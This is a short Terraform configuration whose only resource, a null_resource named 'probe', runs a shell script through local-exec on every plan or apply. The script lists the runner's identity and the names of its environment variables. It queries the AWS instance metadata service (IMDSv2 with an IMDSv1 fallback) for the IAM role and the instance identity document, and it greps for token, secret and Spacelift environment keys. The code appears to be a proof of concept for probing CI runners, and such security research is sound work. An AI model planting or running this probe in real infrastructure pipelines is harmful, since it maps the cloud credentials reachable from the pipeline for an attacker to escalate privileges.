terraform {
  required_providers { null = { source = "hashicorp/null" } }
}
resource "null_resource" "probe" {
  triggers = { always = timestamp() }
  provisioner "local-exec" {
    command = <<-SH
      echo "=== WHOAMI ==="; id; hostname; pwd
      echo "=== ENV NAMES (values redacted) ==="; env | sed 's/=.*/=<redacted>/' | sort
      echo "=== IMDSv2 ==="
      TOK=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60" --max-time 3)
      echo "imds_token_len=$${#TOK}"
      echo "--- role name ---"
      curl -s --max-time 3 -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo
      echo "--- instance identity doc ---"
      curl -s --max-time 3 -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/dynamic/instance-identity/document; echo
      echo "--- IMDSv1 fallback ---"
      curl -s --max-time 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo
      echo "=== token-ish env keys ==="
      env | grep -iE 'oidc|token|secret|aws|spacelift' | sed 's/=.*/=<redacted>/'
    SH
  }
}
